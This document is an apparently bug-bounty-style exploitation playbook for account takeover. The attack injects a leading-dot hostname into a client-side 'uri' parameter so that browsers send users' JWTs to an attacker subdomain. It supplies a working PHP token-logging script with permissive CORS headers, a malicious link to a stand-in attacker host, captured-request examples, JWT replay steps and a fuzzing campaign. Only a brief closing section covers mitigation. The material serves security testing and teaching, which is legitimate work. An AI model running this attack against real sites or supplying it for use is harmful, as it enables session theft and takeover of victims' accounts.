# Account Takeover via URI Parameter Host Manipulation — JWT Token Theft

## Overview

App concatenates base API hostname with user-supplied `uri`/`url`/`path` param → inject leading dot (`.attacker.example.com`) → browser sends `Authorization: Bearer` JWT to attacker subdomain → replay against real API.

Client-side — differs from SSRF.

## Indicators of Vulnerability

- Share/embed/preview endpoints accepting `uri`, `url`, or `path` param
- Client-side JS constructing API request URLs by appending param to base API hostname
- `Authorization: Bearer` sent in JS-initiated requests
- App doesn't validate constructed URL against allowlisted host before sending
- CORS preflight (`OPTIONS`) to constructed URL confirms credentialed request incoming

## Exploitation Methodology

1. **Identify vulnerable parameter** — Find endpoints where `uri`/`url`/`path` influences API request destination. Look for `apiHost + uriParam` patterns in JS.
2. **Inject oast.pro callback** — Set param to `.UNIQUE-ID.oast.pro`. DNS/HTTP interaction → param controls request host.
3. **Register attacker subdomain** — Register `api.target.example.com.attacker.example.com`. Configure CORS headers matching front-end's OPTIONS preflight.
4. **Host token logging script** — Log all incoming headers (capture `Authorization: Bearer`) + return appropriate CORS response.
5. **Craft malicious link** — Deliver share URL with injected domain to victim.
6. **Capture and replay JWT** — Retrieve JWT from server log, make authenticated requests against real API.

## Example Requests and Responses

### Step 1 — Vulnerable Pattern in JS

```javascript
const apiBase = "https://api.target.example.com";
const uri = new URLSearchParams(location.search).get("uri");
fetch(apiBase + uri, {
  headers: { "Authorization": "Bearer " + getJWT() }
});

// Injecting uri=.attacker.example.com constructs:
// https://api.target.example.com.attacker.example.com
```

### Step 2 — Discovery with oast.pro

```
https://target.example.com/share/endpoint?uri=.UNIQUE-ID.oast.pro
# DNS/HTTP interaction → param controls host
# Check for Authorization header to confirm JWT theft possible
```

### Step 3 — Attacker PHP Token Logger

```php
<?php
header("Server: nginx");
header("Content-Type: text/html; charset=UTF-8");
header("Cache-Control: private, no-store, no-cache");
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: GET, DELETE, PATCH, OPTIONS");
header("Access-Control-Allow-Headers: Authorization, Content-Type, Location, User-Agent");
header("Allow: GET,DELETE,PATCH,OPTIONS");

$fp = fopen('logs.html', 'a+');
foreach (getallheaders() as $name => $value) {
    fwrite($fp, "[" . $name . "]: " . $value . "\n");
}
fclose($fp);
?>
```

### Step 4 — Malicious Link

```
https://target.example.com/share/endpoint?uri=.attacker.example.com
# Front-end constructs: https://api.target.example.com.attacker.example.com/
```

### Step 5 — Browser Requests to Attacker

```http
OPTIONS / HTTP/1.1
Host: api.target.example.com.attacker.example.com
Origin: https://target.example.com
Access-Control-Request-Method: GET
Access-Control-Request-Headers: Authorization

GET / HTTP/1.1
Host: api.target.example.com.attacker.example.com
Origin: https://target.example.com
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...   ← victim's JWT
```

### Step 6 — Replay JWT

```http
GET /api/v1/user/profile HTTP/1.1
Host: api.target.example.com
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

## Validation

- Confirm host influence via oast.pro DNS/HTTP interaction before registering attack domain.
- Show JWT in `logs.html` on attacker server.
- Replay captured JWT against protected API endpoint, show victim account data.
- Confirm token validity at `https://jwt.io/#debugger-io`, check `sub`/`uid` claim.

## Fuzzing Additional Injection Characters

```bash
# Characters altering hostname resolution in URL concatenation:
# .  → appends subdomain level (primary technique)
# @  → changes userinfo/host boundary
# #  → fragment
# ?  → query param — may break URL before hostname
# \  → backslash — some parsers treat as path separator
# // → protocol-relative URL — may override entire host
# %00 → null byte — may terminate hostname parsing

# Caido Automate campaign:
https://target.example.com/share?uri=FUZZ.UNIQUE-ID.oast.pro
```

## Key Takeaways

- User-supplied params must never be concatenated into API request hostnames without strict allowlist validation.
- Leading dot injection + attacker subdomain registration sufficient to redirect authenticated API requests.
- Permissive CORS response on attacker server allows credentialed request, leaking `Authorization` header.
- Client-side vuln — cannot be mitigated purely by network controls.
- Fuzz URI/path params with `.`, `@`, `#`, `?`, `\`, `//` to discover host manipulation vectors.
